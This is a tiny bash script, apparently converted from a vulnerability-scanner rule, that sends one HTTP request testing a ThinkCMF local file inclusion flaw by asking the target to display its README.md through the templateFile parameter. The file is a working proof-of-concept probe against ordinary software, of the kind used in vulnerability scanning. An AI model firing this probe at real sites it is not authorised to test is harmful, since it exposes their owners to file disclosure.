#!/bin/bash
# Converted from pocs\thinkcmf-lfi.yml


echo "Using ./bin/httpie.exe to run rule r0..."
./bin/httpie.exe GET "$1/?a=display&templateFile=README.md"
